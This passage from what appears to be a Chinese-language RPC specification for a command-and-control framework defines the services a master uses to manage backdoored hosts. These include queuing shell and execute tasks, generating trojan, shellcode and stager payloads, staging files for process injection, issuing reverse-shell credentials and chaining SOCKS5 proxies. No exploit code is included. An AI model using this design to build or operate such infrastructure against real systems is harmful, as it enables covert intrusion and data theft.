| File | `PutCredential` / `ListCredentials` / `GetCredential` / `DelCredential` | `UNIMPLEMENTED` | 提示「文件节点版本过低」；未声明 `cred_store_v1` 时凭据本入口降级 |
| NC | `ReleaseOperatorSession` | `UNIMPLEMENTED` | 占用保留到节点侧凭证有效期结束 |
| NC | `CreateAccessCredential` | `UNIMPLEMENTED` | 提示「该节点未升级、不支持接入鉴权」 |
| Proxy | `GetClientKey` | `UNIMPLEMENTED` | 提示「该节点未升级、不支持取回客户端凭据」 |
| Proxy | `ProbePort` | `UNIMPLEMENTED` | 提示「该节点未升级、不支持端口探测」；新建转发弹窗降级为操作员手填端口（创建仍校验端口区间） |
| Proxy | `ProbeForwardTarget` | `UNIMPLEMENTED` | 提示「该节点未升级、不支持经转发探测目标」；TOP 编排的探测边不可用（不视为节点故障） |
| Proxy | `CreateUpstreamLink` / `ListUpstreamLinks` / `RemoveUpstreamLink` | `UNIMPLEMENTED` | 提示「该节点未升级、不支持互联通道」；`exit_mode=upstream` 的转发与多级接力不可编排（能力清单相关工具不出现，fail-closed） |

统一规则：

- **可选能力探测不污染节点离线原因**：`UNIMPLEMENTED` 既不写台账 `last_error`，也不改变
  节点在线状态。旧节点免升级、免重新探活。
- **可选方法不升规范标识**：`nc/v1`、`proxy/v1`、`file/v1`、`http/v1` 在新增可选方法后
  **保持不变**。
- **可选方法的调用方必须显式区分**：master 侧有 `Call<Kind>Optional` 变体，命中
  `UNIMPLEMENTED` 时直接返回、不写台账；其它错误仍照常写回。

## 4. 方法总索引

五套服务共 **63 个方法**，其中 **24 个可选**。本表是「master 能对 worker 做什么」的单页视图；
逐方法语义见 §5，机读版本见 `spec/rpc-manifest.json`。

### 4.1 ListenerWorkerService（19 个：10 必需 + 9 可选）

| 方法 | 必需性 | 调用方 | 幂等 | 超时 | 说明 |
|---|---|---|---|---|---|
| `GetStatus` | 必需 | master | 是 | 8s | 探活与状态透传（节点身份、在线主机数、队列任务数、uptime、公开端点） |
| `ListHosts` | 必需 | master | 是 | 30s | 本节点全部主机（分页方法的降级路径） |
| `ListHostsPaged` | **可选** | master | 是 | 30s | 节点侧分页 + 关键字/状态过滤 + 统计 |
| `GetHostInfo` | 必需 | master | 是 | 8s / 5s / 12s | 单主机详情（含进程/目录缓存） |
| `RemoveHost` | 必需 | master | **否**（不可撤销） | 8s | 移除主机及其任务与目录缓存 |
| `SetHostRemark` | 必需 | master | 是 | 8s | 修改/清空主机备注 |
| `SendCommand` | 必需 | master | **否** | 10s | 任务入队；`Ack.task_id` 回传本次任务 UUID |
| `GetTaskResults` | 必需 | master | 是 | 8s / 10s | 任务结果代理（可按任务标识/类型/时间/分片过滤） |
| `ClearTaskResults` | 必需 | master | **否**（不可撤销） | 10s | 清空该主机的任务结果 |
| `GetFileDir` | 必需 | master | 是 | 8s | 目录缓存读取（0xA4 结果） |
| `GetBuilderMenu` | **可选** | master | 是 | 8s | 标准五段式生成参数菜单与帮助 |
| `GeneratePayload` | **可选** | master | **否** | 10min | 按菜单键生成载荷；产物经数据面推给文件节点 |
| `ModConfig` | 必需 | master | 是 | 8s | 改回连公网地址（写回本地配置，后续编译同步） |
| `ConsoleExec` | **可选** | master | **否** | 30s | 节点控制台命令执行（一行命令 → 文本输出） |
| `HostExec` | **可选** | master | **否** | 30s | 主机后门指令执行（整行指令 → 至多一条任务或本地输出） |

### 4.2 FileWorkerService（20 个：13 必需 + 7 可选）

| 方法 | 必需性 | 调用方 | 幂等 | 超时 | 说明 |
|---|---|---|---|---|---|
| `PutObject` | 必需 | *（当前无 master 调用方）* | **否** | 不限时 | 512KB 分片乱序写（控制面写入；产物推送已改走数据面，见 §6.5） |
| `GetObject` | 必需 | master | 是 | 2min | 分片读（读 file 桶对象等） |
| `StatObject` | 必需 | master | 是 | 8s | 对象存在性与大小确认（编排前校验） |
| `DeleteObject` | 必需 | master | **否** | 8s | 删除对象 |
| `ListObjects` | 必需 | *（当前无 master 调用方）* | 是 | 8s | 按桶与前缀列举对象 |
| `GetPluginMeta` | 必需 | master | 是 | 8s | 插件元数据 |
| `ListFileMeta` | 必需 | master | 是 | 8s | 按类别列举元数据（插件项含 BOF `manifest`） |
| `DeleteFileMeta` | 必需 | master | **否** | 8s | 删除元数据记录 |
| `RegisterFileMeta` | 必需 | master | 是 | 8s | 登记元数据（操作员上传后） |
| `GrantTransfer` | 必需 | master | **否**（凭据一次性） | 8s | 铸发被控端直传凭据（PULL / PUSH） |
| `GrantOperatorAccess` | 必需 | master | **否**（凭据短 TTL） | 8s | 铸发操作员直连凭证 |
| `GrantCurlUpload` | **可选** | master | **否**（受理即失效） | 8s | 铸发一次性 curl 上传凭证（固定落 sync 桶） |
| `ListCurlUploads` | **可选** | master | 是 | 8s | 列出存活的 curl 上传凭证（**只回元数据，不回凭证本体**） |
| `RevokeCurlUpload` | **可选** | master | 是 | 8s | 按凭证标识撤销一把尚未使用的凭证 |
| `ProcessPlugin` | 必需 | master | **否** | 8s | 解包 temp 桶里的插件 zip 并登记 |
| `GetStatus` | 必需 | master | 是 | 5s | 探活与各分区用量 |

> `PutObject` 与 `ListObjects` 当前没有 master 调用方：编译产物推送已整体改走数据面
> （见 §6.5），元数据由数据面按凭据绑定的类别自动登记。方法保留在契约里供第三方与后续
> 场景使用。

### 4.3 PtyWorkerService（3 个：全必需）

| 方法 | 必需性 | 调用方 | 幂等 | 超时 | 说明 |
|---|---|---|---|---|---|
| `GetStatus` | 必需 | master | 是 | 8s | 探活与状态；meta_json 带终端端点公开地址 |
| `CreateSession` | 必需 | master | **否** | 10s | 预建会话并铸发双侧凭证 |
| `CloseSession` | 必需 | master | 是 | 8s | 主动结束会话（编排失败时回收凭证） |

### 4.4 NcWorkerService（8 个：6 必需 + 2 可选）

| 方法 | 必需性 | 调用方 | 幂等 | 超时 | 说明 |
|---|---|---|---|---|---|
| `GetStatus` | 必需 | master | 是 | 8s | 探活与状态；meta_json 带终端端点地址、随机路由与 `shell_ports` |
| `ListHosts` | 必需 | master | 是 | 8s | 在线 + 离线历史（`alive_only` 可只取在线） |
| `SetHostRemark` | 必需 | master | 是 | 8s | 修改/清空主机备注 |
| `CloseHost` | 必需 | master | **否** | 8s | 下线：关闭裸 TCP 并置离线 |
| `RemoveHost` | 必需 | master | **否** | 8s | 删除离线记录（在线记录返回失败） |
| `CreateOperatorSession` | 必需 | master | **否** | 10s | 铸发一次性操作员凭证并原子预占主机 |
| `ReleaseOperatorSession` | **可选** | master | 是（重复释放返回可读失败且不改状态） | 10s | 释放**尚未挂载**的待接入预占 |
| `CreateAccessCredential` | **可选** | master | **否** | 10s | 铸发一次性反弹接入凭据 |

### 4.5 ProxyWorkerService（13 个：7 必需 + 6 可选）

| 方法 | 必需性 | 调用方 | 幂等 | 超时 | 说明 |
|---|---|---|---|---|---|
| `GetStatus` | 必需 | master | 是 | 8s | 探活与状态；meta_json 带数据面地址、隧道路由、绑定地址、端口区间与 `features` |
| `CreateForward` | 必需 | master | 是（`forward_id` 为幂等键） | 10s | 绑定监听端口并铸发 16 位转发 key；模式矩阵见 §5.5 |
| `CloseForward` | 必需 | master | **否** | 8s | 关监听器、控制 WS 4001、全部 stream |
| `RemoveForward` | 必需 | master | **否** | 10s | 关停并删除记录（回滚/清理） |
| `ListForwards` | 必需 | master | 是 | 8s | 转发列表（**不含 access key、控制 ws 地址与客户端凭据**） |
| `SetForwardRemark` | 必需 | master | 是 | 8s | 修改/清空备注 |
| `GetForwardTask` | 必需 | master | 是 | 10s | 重新下发：取回任务内容（新节点六段；旧节点四段，master 原样下发）；仅 active、`exit_mode=beacon` 且控制隧道未连接时返回 |
| `GetClientKey` | **可选** | master | 是 | 10s | 取回外部客户端凭据 |
| `ProbePort` | **可选** | master | 是（只读） | 8s | `port=0` 推荐空闲端口；`port>0` 检查占用/越界 |
| `ProbeForwardTarget` | **可选** | master | 是（只读） | `timeout_ms`+5s | 经一条转发探测目标连通性（SOCKS5 动态目标 / 固定目标转发自身目标；TOP 编排与控制台「测试连通」；`timeout_ms` 缺省 8000、上限 30000） |
| `CreateUpstreamLink` | **可选** | master | 是（`link_id` 为幂等键） | 20s | 创建到上游代理节点的互联通道（SOCKS5 出口；含一次握手验证） |
| `ListUpstreamLinks` | **可选** | master | 是 | 8s | 互联通道列表（**不含凭据**） |
| `RemoveUpstreamLink` | **可选** | master | **否**（不存在时幂等成功） | 10s | 删除互联通道 |

## 5. 五套服务定义

每套服务的结构一致：**职责边界**（谁实现、谁调用、什么不归它管）→ **方法表** →
**关键语义**（凭据模型、幂等性、降级）→ **master 侧编排**。

### 5.1 ListenerWorkerService（监听器节点实现，master 调用）

**协议中立**：本规范只约定 master 与监听器之间可观测的接口——主机台账、指令下发、
结果取回、节点状态。master MUST NOT 约束、依赖或推断监听器与后门之间的交互方式：
传输协议、加密封装、上线握手、心跳机制一律由监听器实现者自行定义。内置实现走 HTTP
控制面（细节见 §7），第三方实现可走 TCP / DNS 或任意自定义通道，master 对它们的调用
路径完全一致。协议身份由节点自述的规范标识区分（`WorkerStatus.spec`），master MUST NOT
因协议标识不同于内置缺省而拒绝添加、拒绝调用或写入离线原因。

语义：主机注册表、任务队列、执行结果全在节点本地；常规任务内容（type + content）由 master
拼好，节点只排队；`HostExec` 路径由监听器节点的指令注册表把整行指令翻译成至多一条任务
（见下方「主机后门指令」），任务内容对 `SendCommand` 仍是不透明字节串。

**本规范不承载实时能力**：超级终端（PTY）需要实时长连接。但终端通道与后门的传输方式
无关——后门可以主动对独立终端节点发起出站 WebSocket 连接，因此 HTTP 轮询的后门一样能用
超级终端；终端会话归 `PtyWorkerService`（§5.3）那套规范，监听器只把 0xB3 当普通任务中转。

| 分组 | 方法 | 说明 |
|---|---|---|
| 状态/主机 | `GetStatus(Empty) → WorkerStatus` | 探活与状态（节点身份、在线主机数/队列任务数/uptime、公开端点 meta_json） |
| | `ListHosts(Empty) → HostList` | 本节点全部主机（进入节点时调用） |
| | `ListHostsPaged(ListHostsReq) → ListHostsRsp` | **可选方法**：按页列举主机并返回统计（见下方「主机列表分页」） |
| | `GetHostInfo(HostIdReq) → HostInfoMsg` | 单主机详情（含进程/目录缓存） |
| | `RemoveHost(HostIdReq) → Ack` | 移除主机及其任务与目录缓存 |
| | `SetHostRemark(SetHostRemarkReq) → Ack` | 主机备注 |
| 指令 | `SendCommand(SendCommandReq) → Ack` | `{host_id,type,content,operator}` → 入本地队列 + 落 c2_task_log；`Ack.task_id` 回传本次任务的 UUID（additive，字段号 3）；队列满时拒绝并把原因写进任务日志行（见下） |
| | `GetTaskResults(TaskQueryReq) → TaskResultList` | 结果代理（前端轮询触发）；请求带可选过滤与分片字段（additive） |
| | `ClearTaskResults(HostIdReq) → Ack` | 管理员清日志 |
| | `GetFileDir(HostDirReq) → HostDirRsp` | 目录缓存读取（0xA4 结果） |
| 生成菜单 | `GetBuilderMenu(BuilderMenuReq) → BuilderMenuRsp` | 按当前 os/arch 返回标准五段式生成参数菜单与帮助 |
| 植入物 | `GeneratePayload(GeneratePayloadReq) → GeneratePayloadRsp` | 按菜单键生成载荷；产物统一落 trojan 桶并登记元数据，windows/stager 额外写 shellcode 常驻 key |
| 运维 | `ModConfig(ModConfigReq) → Ack` | 改回连公网地址（写回本地配置，重启不回退；同步后续编译） |
| 运维 | `ConsoleExec(ConsoleExecReq) → ConsoleExecRsp` | **可选方法**：节点控制台命令执行（见下方「节点控制台」） |
| 运维 | `HostExec(HostExecReq) → HostExecRsp` | **可选方法**：主机后门指令执行（见下方「主机后门指令」） |

**主机信息字段的语义分工**（三者不要混用）：

| 字段 | 含义 |
|---|---|
| `HostInfoMsg.current_process` | 后门上线/心跳上报的当前进程（PID），控制台展示用 |
| `HostInfoMsg.process` | 0xA2 的**旧格式**进程列表缓存 |
| `HostInfoMsg.process_json` / `process_at` | 0xA2 的 **v2 原文**与 worker 接收该快照的 Unix 毫秒 |

**任务标识与结果查询（additive 演进）**：

- `Ack.task_id`（`common.proto` 字段号 3）：`SendCommand` 成功入队后回传本次任务的
  `c2_task_log.id`（UUID v4）。它是**对外稳定标识**，与后门回报用的内部纳秒令牌
  （`c2_task_log.token`）不是同一个东西——调用方 MUST NOT 拿后者做结果匹配。
  旧 worker 不填该字段（proto3 缺省空串），调用方按**任务日志降级路径**处理：
  按主机 + 类型 + 时间区间过滤，不猜「最新一条」。
- `GetTaskResults` 的请求类型由 `HostIdReq` 换成 `TaskQueryReq`；字段 1 `host_id`
  与旧 `HostIdReq` 完全一致，旧 worker 忽略其余字段并返回全量，由 master 二次过滤。
  新增字段全部可选：

  | 字段 | 语义 |
  |---|---|
  | `host_id = 1` | 主机 ID（与旧 `HostIdReq` 一致） |
  | `task_id = 2` | 精确任务标识（UUID）；空表示不限 |
  | `type = 3` | 任务类型码，如 `0xA1`；空表示不限 |
  | `time_from = 4` / `time_to = 5` | Unix 秒区间（含端点）；0 表示不限 |
  | `limit = 6` / `offset = 7` | 分片条数 / 跳过条数；0 表示不限 / 从头 |

  排序固定为 `task_time` 倒序、同秒按 `id` 倒序，保证分页不重不漏。
  master MUST 在自己这侧再过滤与裁剪一次，不依赖 worker 的 limit/offset。
  `task_id` 是后门线格式之外的字段，**不进入后门报文**，四棵 Beacons 模板树无需改动。

**待执行任务队列的容量与拒绝留痕**：

节点的待执行任务队列是内存态、按主机维度的 FIFO（一次心跳取走一条）。内置
`http/v1` 实现给节点上**全部**待执行任务设了与主机数量无关的硬上界
**50 条**（`hostmgr.MaxPendingTasks`，内置常量，不进配置）；每主机另有 16 MiB
内容体积上限，两者正交。

- 入队失败（节点队列已满 / 单主机内容超限）时，`SendCommand` MUST 返回
  `Ack{ok:false, message}`（message 含「任务队列已满」与当前上限），任务 MUST NOT 入队，
  MUST NOT 改变已排队任务的顺序、主机会话或在线状态。
- 任务日志行 MUST 先于入队写入；入队失败时 MUST 保留该行并把失败原因写进 `result`。
  操作员在主机「执行日志」窗口（轮询 `c2_task_log`，`result` 非空即终态）看到的就是
  这条记录，刷新与换人查看都仍在。该行没有对应内存任务，后门取任务只走内存队列，
  绝不会执行它。
- 队列是内存态：节点重启后清空；重启前已排队未执行的任务日志行会保持「等待回报」。
- 该上限属于内置实现的本地容量策略，不在 RPC 契约内，对第三方监听器实现不构成约束。

**主机列表分页（可选方法）**：

`ListHosts` 返回整表主机，主机规模上去后线缆载荷与 master 内存都是 O(全量)。
`ListHostsPaged` 让分页发生在节点侧。

| 字段 | 语义 |
|---|---|
| `limit = 1` | 每页条数；`<=0` 取缺省 20，超过上限 200 按上限截断 |
| `offset = 2` | 跳过的条数；`<0` 取 0 |
| `keyword = 3` | 关键字：对本地 IP、出口 IP、主机名、运行账户、备注做模糊匹配（大小写不敏感，`%` / `_` 按字面匹配）；空表示不过滤 |
| `status = 4` | `online` / `offline`；空或未知取值表示不过滤 |

应答 `ListHostsRsp`：`hosts` 为当页主机，`total` / `all` / `online` / `offline` 为统计。

- 排序固定为最近心跳倒序（与 `ListHosts` 一致）。
- 在线判定 MUST 用节点侧的内存会话状态（惰性恢复、尚未收到过心跳的主机算离线）；
  master 拿不到这份状态，因此**不得**在 master 侧重算。
- 统计口径：`all` / `online` / `offline` 按**关键字过滤后**的集合给出；
  `total` 是关键字与状态共同命中的条数（分页器总数）。
- 关键字过滤在 SQL 侧用 LIKE 收敛扫描范围；状态过滤在 Go 侧二次过滤（在线状态
  无法用 SQL 表达）。数据库扫描量仍是 O(命中行)，但**线缆载荷、master 内存与
  浏览器渲染**降到 O(页大小)。

**降级（wire 兼容）**：

- 旧节点没有这个方法，回 `UNIMPLEMENTED`。master MUST 降级为「整表列举后本地过滤与分页」
  （`ListHosts` + master 侧过滤/切页），功能不缺失。
- 该降级探测 MUST NOT 把节点标记为不可用（不写台账离线原因）——旧节点免升级、免重新探活。
- master 调用节点的超时取 `master.rpc_timeout_seconds`（缺省 30 秒），不再硬编码 8 秒。

**节点控制台（可选方法）**：

`ConsoleExec` 是监听器节点的私属运维通道：master 只搬运「一行命令 → 文本输出」，
命令集完全由节点实现者定义（第三方经 `listenerworker.ConsoleProvider` 注册，
`help` 是 SDK 固定保留命令），master 不解释也不校验命令语义。控制台入口
`POST /api/v1/c2/worker/console` 要 `worker:danger`——命令内容由开发者自定义，
master 无法预知风险；MCP 工具 `worker.console.exec` 按次危险命令判定复用
`commandRiskCheck`。

- 请求 `ConsoleExecReq{command, operator}`：`command` 是整行原文（上限 4096 字节），
  `operator` 仅用于节点侧日志归属。
- 应答 `ConsoleExecRsp{ok, message, output}`：业务失败（未知命令、引号未闭合、执行
  出错、超时、panic）一律 `ok=false + message`，**不用 gRPC 错误码**——错误码会被
  master 记为节点故障。
- 节点侧 MUST 自行限时（`min(调用方剩余 deadline − 1s, 25s)`），到点先回业务失败
  「命令执行超时」——绝不让 master 侧 deadline 到期产生 `DeadlineExceeded`。
- 单命令 panic MUST 被 recover（单命令崩溃不带走节点进程）；输出按 64KiB 截断加尾标。
- 日志卫生：master 审计只记命令行与结果（action `worker_console_exec`），节点侧
  system_log 只记命令与操作员；**输出正文不落任何日志**（输出由开发者命令决定，
  无法保证不含敏感材料）。
- 降级：旧节点回 `UNIMPLEMENTED`，master 返回业务提示「节点未升级或未实现控制台」，
  不写台账离线原因。实现该能力的节点在 `meta_json.features` 声明 `console_v1`
  （仅作前端提示徽标，不是入口硬门槛——features 只在探活时刷新）。
- master 侧超时接 `master.rpc_timeout_seconds`（本条链路与主机列表链路共用该配置）。

**内置 `http/v1` 节点的命令集**：`status` / `hosts` / `sessions` / `queue` / `version`
（`help` 由 SDK 渲染；命令集随二进制编译，探活时节点自述 `console_v1`）。其中
`queue` 是队列运维入口，也是内置控制台里唯一的写命令入口：

- `queue`（等价 `queue list`）：按入队顺序列出节点全部待执行任务的元数据——任务 ID
  前 8 位、主机（短 ID + 主机名）、类型、操作员、入队时间、内容大小——并显示容量
  `n/50`。只读；不输出任务内容正文与任何凭据；空队列给出明确提示。
- `queue cancel <任务ID>`：按**唯一前缀**（至少 8 位）从内存队列原子移除一条尚未被
  主机取走的任务，回报被取消任务的摘要，并把该任务日志行的 `result` 置为「已取消」
  终态（**保留行**，不删除）。已被心跳取走、前缀歧义、前缀过短或不存在时一律以
  `ok=false + message` 说明原因，不谎报成功。
- `status` / `sessions` 把「待取任务」显示为 `n/50`，让容量在诊断输出里可见。

`queue cancel` 只改节点自己的内存队列与任务日志行，不触碰主机；鉴权由控制台入口
（`worker:danger`）与 MCP 按次危险判定承担，节点侧 `system_log` 记「操作员 + 命令行」，
输出正文不落日志。并发安全由 `hostmgr` 的加锁方法保证：`Take` 与 `Cancel` 互斥，
不存在「已被取走又被取消」的窗口。

**主机后门指令（可选方法）**：

`HostExec` 是主机操作面：master 只把整行后门指令与操作员透传给监听器，节点解析指令、
校验主机与指令可用性，并翻译为至多一条任务或立即文本输出。请求
`HostExecReq{host_id, command, operator}`（`command` 上限 64 KiB，是操作员输入的整行
原文）；应答 `HostExecRsp{ok, message, output, task_id, queued, task_type}`。

- **固定指令**：`shell <命令>`（命令名之后余下原文透传）、`execute <路径> [参数...]`
  （直接执行程序，引号感知分词）、`help [指令名]`（SDK 固定渲染，不产生任务）。
  `shell` / `execute` 是每个实现主机指令的监听器都必须注册的固定指令；其余指令由
  实现者自定义。`help` 列出当前监听器注册的全部指令，并标注「当前主机不可用」项。
- **任务生成**：任务类指令 MUST 经既有 `SendCommand` 语义入队与落任务日志（先落
  `c2_task_log`、再入内存队列、受队列/体积上限约束、结果按 `(host_id, token)` 回写）；
  执行器 MUST NOT 自行建队列。内置 `http/v1` 映射 `shell` → `0xA1`、`execute` → `0xB2`、
  扩展指令 `sleep` → `0x002`，不新增任务类型。
- **护栏**：业务失败（空指令、超长、未知指令、参数不合法、主机离线、队列满、执行
  超时、panic）一律 `ok=false + message`，不用 gRPC 错误码；节点侧单指令预算不超过
  10 秒，输出按 64 KiB 截断，单条指令崩溃不影响节点进程。节点 `system_log` 只记
  「操作员 + 命令行」，输出正文不落日志。
- **降级**：未实现 `HostExec` 的节点回 `UNIMPLEMENTED`；master 返回可读业务错误
  「节点未实现主机指令」，不回落为 shell 任务、不写台账离线原因。
- **声明**：实现该能力的节点 MUST 在 `meta_json.features` 声明 `host_command_v1`；
  能力清单 SHOULD 声明 `host.command` / `host.command.help`。

**标准生成菜单与通用生成（`builder-menu/v1`，additive）**：

- `GetBuilderMenu {os, arch}`：os/arch 为空表示请求节点默认组合。worker 按当前工具链/模板
  与所选组合返回固定五段：`target_os`、`target_arch`、`compile_options`、`payload_generation`、
  `special_params`。`BuilderMenu.menu_version` 固定 `builder-menu/v1`，`os/arch` 回带节点实际
  采用值，`available` 表示当前组合是否存在可用载荷。每段必须有非空 `help`、`enabled` 与
  （不可用时）`disabled_reason`；每个选项有 `value/label/help/enabled/disabled_reason/
  default_selected/admin_only`。旧 worker 未实现该方法时返回 `UNIMPLEMENTED`，master 构造
  五段全禁用菜单并提示升级，且 MUST NOT 把该错误写入台账 `last_error`。
- `GeneratePayload {payload, os, arch, compile_options[], special_params, fileworker,
  file_rpc_addr, file_meta_json, operator, yun, push_grants}`：按菜单键生成。`push_grants`
  是 master 向文件节点申请的一次性推送凭据（`ArtifactPushGrants {beacon_addr,
  trojan_credential, shellcode_credential}`，additive），监听器节点凭它把产物经文件节点
  数据面推上去；旧 master 不带该字段时，节点 MUST 返回可读的失败说明（无凭据即无法推送），
  MUST NOT 回退到任何控制面写入路径。内置 `http/v1` 的 payload 键为 `trojan` /
  `windows_shellcode` / `stager` / `linux_loader`；编译选项键为 `upx` / `garble` / `nocgo` /
  `http_set`。worker MUST 二次校验 payload/os/arch/选项是否在菜单中且可用，非法请求返回
  `ok=false` 且不产生产物；`special_params` 按不可信输入处理，内置节点置灰不使用。
- **落库走数据面，不走控制面 RPC**：监听器节点用 `push_grants` 的一次性凭据把产物推到文件
  节点**数据面**——与被控端回传文件完全同构（凭据握手换一次性会话密钥 → 分片加密上传 →
  传完凭据即失效，字节流不经 master）。所有通用产物落 `trojan` 桶，对象 key 由文件节点
  生成并在握手应答里回带；元数据 `extra` 为 `operator|arch|payload_salt`（第三段是载荷标识，
  见 §7.1），由数据面按凭据绑定的类别自动登记。`windows_shellcode` / `stager` 另用一把
  绑定固定 key 的凭据写 `shellcode` 桶常驻 key `windows` / `stager`。响应只含
  `payload/filename/object_key/shellcode_object_key/size/size_bytes/sha256/artifact_role`，
  MUST NOT 含下载凭证、数据面地址、产物字节或任何推送凭据；master 仅在 `artifact_role`
  非空且 `shellcode_object_key`、`sha256` 齐全时写 `payload_artifact`——该台账只服务
  「后门生成器」流程；0xA3 进程克隆与 0xB4 进程注入改为现场生成载荷并推送到操作员选定的
  文件节点，不再按台账取用历史产物，其可追溯性走 `trojan` 桶的后门产物元数据。响应里的
  `shellcode_object_key` 回填**本次实际落地**的对象 key：生成器流程是常驻 key，注入流程是
  中转分区下的本次请求独立 key。
- `GeneratePayloadReq` 里的 `file_rpc_addr` + `file_meta_json` 是产物落点（master 从台账
  解析）；http_bind_worker 编译时把 `file_meta_json` 里的 `public_addr_beacon` 与 `routes`
  写入后门配置（RSERVER/RPORT/RAPI，作为无指令期默认数据面），同时把本节点 `profile`、
  RSA 公钥、`beacon_salt` 与 TLS pin 写入 `config/conf.go`；编译完按需拨号该 fileworker
  推送产物。profile 缺失或非法时 MUST 中止生成。控制面挂载前缀来自 `profile.mount_prefix`，
  6 条随机路由的值与下标不变；数据面路径仍固定为 `/api/v1 + RAPI[i]`。
- 旧 `GenerateTrojan` / `GenerateShellcode` 及其配套消息已移除：载荷生成只经
  `GetBuilderMenu` + `GeneratePayload` 一条路径，产物下载统一走文件管理与后门产物历史的
  `GrantOperatorAccess`。**master 与 http_bind_worker 必须同批升级**（旧 master 调新节点
  已删除的方法会得到 `UNIMPLEMENTED`，新 master 对旧节点提示「版本过旧」）。

**proto additive 字段**：`HostInfoMsg.caps`（后门任务能力，逗号分隔；`proc_inject_v1` 分段注入、
`proc_clone_v1` 进程克隆、`proc_list_v2` v2 进程快照、`proc_kill_v1` 终止进程、
`linux_memfd_v1` Linux 插件内存加载）、`HostInfoMsg.process_json` / `process_at`
（v2 进程快照原文与 worker 接收毫秒）、`GeneratePayloadRsp.size_bytes` / `sha256`
（产物大小与摘要，供 master 写产物台账与注入 fail-closed）。旧 worker 不填时按空值/0 处理，
master MUST 拒绝使用无摘要的产物注入。

### 5.2 FileWorkerService（fileworker 实现，master 调用）——文件管理规范

职责边界：对象存储 + 元数据 + 直传授权。**字节流一律不经 master**——三类直传凭据都由
文件节点铸造，master 只做编排。

| 分组 | 方法 | 说明 |
|---|---|---|
| 对象 | `PutObject(stream PutChunk) → ObjectInfoMsg` | 512KB 分片乱序写（控制面写入；产物推送已改走数据面，见 §6.5） |
| | `GetObject(GetObjectReq) → stream GetChunk` | 分片读（控制面取小对象） |
| | `StatObject` / `DeleteObject` / `ListObjects` | 对象运维 |
| 元数据 | `GetPluginMeta` / `ListFileMeta` / `DeleteFileMeta` / `RegisterFileMeta` | 插件/回传/木马元数据（操作员浏览/删除的控制面通道）；`ListFileMeta` 的插件项含 `manifest` 字段（additive） |
| 直传授权 | `GrantTransfer(GrantTransferReq) → GrantTransferRsp` | **铸发一次性直传 token**（见 §6.1）：PULL 绑被控端取件分区，PUSH 绑回传或产物分区（见 §6.5） |
| | `GrantOperatorAccess(GrantOperatorAccessReq) → GrantOperatorAccessRsp` | **铸发操作员临时访问凭证**（见 §6.6） |
| | `GrantCurlUpload(GrantCurlUploadReq) → GrantCurlUploadRsp` | **铸发一次性 curl 上传凭证**（见 §6.8；目标分区固定 sync，签发方不可指定） |
| | `ListCurlUploads(ListCurlUploadsReq) → ListCurlUploadsRsp` | 列出存活的 curl 上传凭证（**只回元数据，不回凭证本体**） |
| | `RevokeCurlUpload(RevokeCurlUploadReq) → Ack` | 按凭证标识撤销一把尚未使用的凭证 |
| 加工 | `ProcessPlugin(ProcessPluginReq) → Ack` | 解包 temp 桶里的插件 zip 并登记（旧操作员接口的 RPC 化）；BOF 包接受 `main.o/main.obj/main` 或 config.json 的 `binary` 指定，校验 COFF Machine=0x8664 并持久化 manifest；`filetype=elf` 的普通插件校验 ELF magic、`e_type`（ET_EXEC/ET_DYN）与可选 `arch` 对应的 `e_machine` |
| 状态 | `GetStatus(Empty) → WorkerStatus` | 探活与各分区用量 |

桶（bucket）语义：

| 桶 | 用途 | 被控端权限 |
|---|---|---|
| `temp` | 操作员上传给后门的中转文件；注入/克隆载荷按本次请求独立 key 中转（`vb-inject-` 前缀） | 仅凭 PULL token 拉取，取完即删；master 铸发的推送凭据可写入 |
| `file` | 操作员上传的任意文件（持久存储分区） | 仅凭 PULL token 拉取，取件**不删源** |
| `sync` | 后门回传文件 | 仅凭 PUSH token 推送 |
| `plugin` | 插件包/二进制（含 BOF COFF 对象） | 仅凭 PULL token 拉取（0xA8，按对象 key 直取的免凭据路径已下线） |
| `trojan` | 后门产物 | 不开放给被控端；产物推送凭据可写入（见 §6.5） |
| `shellcode` | shellcode 产物 | 常驻 key（`windows` 全量载荷、`stager` 加载器本身）或 master 铸造的 PULL token 绑定对象（0xA3 进程克隆、0xB4 进程注入） |

**中转分区的注入分发物生命周期**：`temp` 桶里 key 以 `vb-inject-` 开头的那一份就是注入
分发物（0xB4/0xA3 的载荷分发副本，存放链路与后门产物一致、字节流不经 master）。文件节点
按对象 key 前缀识别它（不依赖进程内状态或数据库记录，重启后仍可识别存量分发物），并对它
套用两条比普通中转对象更严的规则：

- **30 分钟自动失效**：自最后修改时间起满 30 分钟即失效并被清理，节点以不超过 5 分钟的
  周期执行清扫。被控端取走即删的既有语义不变，且优先于时效清理。
- **100 MiB 容量封顶**：`temp` 桶内分发物合计超 100 MiB 时，按最后修改时间从最老开始
  淘汰，直到回到上限以内；单份分发物自身超限时照常落地并清空全部更老的分发物。额度只
  统计分发物——插件包 staging 等其它中转对象不计入、不被淘汰。核算在**新分发物落地时
  立即执行**（额度是真正的闸门），周期清扫再兜底核算一遍（覆盖节点重启后遗留的超额）。

master 侧相应把注入/克隆的 PULL 凭据有效期钳制在 **1800 秒**（取心跳推导窗口与上限的
较小值）：凭据不比分发物活得久，不会出现「凭据有效、载荷已被清理」的错配。分发物已被
清理、淘汰或取走时，取件返回可读失败原因，不挂起等待。

`GrantTransferReq.bucket` 指定方向的目标分区：PULL 留空默认 `temp`（兼容旧调用方），
PUSH 留空默认 `sync`（被控端回传）；产物推送显式指定 `trojan` 或 `shellcode`（见 §6.5）；
注入/克隆的载荷推送显式指定 `temp` 并绑定本次请求独立的对象 key。
被控端可拉取的分区白名单为 `temp`、`file` 与 `shellcode`（仅 master 为进程克隆/注入铸发，
绑定具体对象、单次消费、TTL 900–3600 秒；注入/克隆取件凭据另受 1800 秒上限约束）。元数据类型
`FileMetaKind` 覆盖 `sync` / `trojan` / `plugin` / `file`（存储文件，主键即对象 key）。

`FileMetaMsg.manifest` 为 additive 字段：仅 BOF 插件项返回规范化清单（arch/entry/args），
非 BOF 插件与升级前的旧记录为空；旧调用方忽略即可。`plugin` 表的 `manifest` 列随
AutoMigrate 自动新增。

### 5.3 PtyWorkerService（pty_worker 实现，master 调用）——终端节点规范

承载**超级终端（PTY）会话**：浏览器与被控端各自与本节点保持 WebSocket 长连接，
节点把两条连接按会话对接成双向管道。字节流**不经 master**，也不经本 RPC 面。

| 分组 | 方法 | 说明 |
|---|---|---|
| 状态 | `GetStatus(Empty) → WorkerStatus` | 探活与状态（master 按需拨号该节点）；meta_json 带终端端点公开地址 |
| 会话 | `CreateSession(CreateSessionReq) → CreateSessionRsp` | **预建会话并铸发双侧凭证**（见下） |
